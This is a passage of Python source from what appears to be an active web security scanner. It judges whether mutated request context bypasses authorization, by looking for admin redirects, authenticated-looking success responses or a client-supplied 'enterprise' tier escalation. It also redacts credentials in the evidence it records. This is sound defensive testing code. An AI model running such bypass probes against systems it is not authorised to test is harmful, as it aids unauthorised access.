        f"mutated_status={mutated.status_code}",
    ]
    mut_text = mutated.text
    base_text = baseline.text
    if _is_error_response(mutated):
        return (
            False,
            signals,
            f"Endpoint rejected the context mutation with HTTP {mutated.status_code}.",
        )

    base_loc = baseline.headers.get("location", "").lower()
    mut_loc = mutated.headers.get("location", "").lower()
    baseline_blocked = baseline.status_code in {400, 401, 403, 405, 409} or (
        baseline.status_code in {302, 303, 307} and "/login" in base_loc
    )

    if (
        mutated.status_code in {302, 303, 307}
        and baseline_blocked
        and "/admin" in mut_loc
        and "/login" not in mut_loc
    ):
        signals.append(f"{bug_type}_bypass_redirect")
        return (
            True,
            signals,
            f"Context-dependent control blocked baseline (HTTP {baseline.status_code}) but redirected mutated context to {mut_loc} ({mutated.status_code}).",
        )

    if mutated.status_code in {200, 201} and _looks_authenticated_success(mut_text):
        if baseline_blocked:
            signals.append(f"{bug_type}_bypassed")
            return (
                True,
                signals,
                f"Context-dependent control blocked baseline (HTTP {baseline.status_code}) but accepted mutated context (HTTP {mutated.status_code}).",
            )
        if bug_type == "context_client_attribute_trust" and (
            '"tier":"enterprise"' in mut_text.replace(" ", "").lower()
            and '"tier":"enterprise"' not in base_text.replace(" ", "").lower()
        ):
            signals.append("client_tier_escalated")
            return (
                True,
                signals,
                "Server granted elevated 'enterprise' context from client-supplied attribute.",
            )
    return (
        False,
        signals,
        "Context-dependent authorization check remained enforced; no bypass observed.",
    )


def _request_evidence(
    method: str, url: str, headers: list[tuple[str, str]], body: str
) -> ContextAccessActiveRequestEvidence:
    safe_headers: list[str] = []
    for k, v in headers:
        lk = k.lower()
        if any(tok in lk for tok in _SENSITIVE):
            safe_headers.append(f"{k}: [redacted]")
        else:
            safe_headers.append(f"{k}: {v[:120]}")
    ct = "absent"
    for k, v in headers:
        if k.lower() == "content-type":
            ct = v.split(";", 1)[0].strip().lower()
            break
    return ContextAccessActiveRequestEvidence(
        method=method.upper(),
        url=url,
        content_type=ct,
        body=_redact_body(body)[:500],
        relevant_headers=safe_headers[:8],
    )


def _response_evidence(response: httpx.Response) -> ContextAccessActiveResponseEvidence:
    safe_headers = []
    for k, v in response.headers.items():
        if k.lower() in {"set-cookie", "authorization"}:
            safe_headers.append(f"{k}: [redacted]")
        elif k.lower() in {"content-type", "location"}:
            safe_headers.append(f"{k}: {v[:120]}")
    return ContextAccessActiveResponseEvidence(
        status_code=response.status_code,
        content_type=(response.headers.get("content-type") or "absent")
        .split(";", 1)[0]
        .strip()
        .lower(),
        body=_redact_body(response.text)[:500],
        relevant_headers=safe_headers[:8],
    )


def _redact_body(text: str) -> str:
    return re.sub(
        r"(?i)(\"(?:password|secret|token|client_secret|authorization)\"\s*:\s*\")[^\"]*(\")",
        r"\1[redacted]\2",
        text,
    )
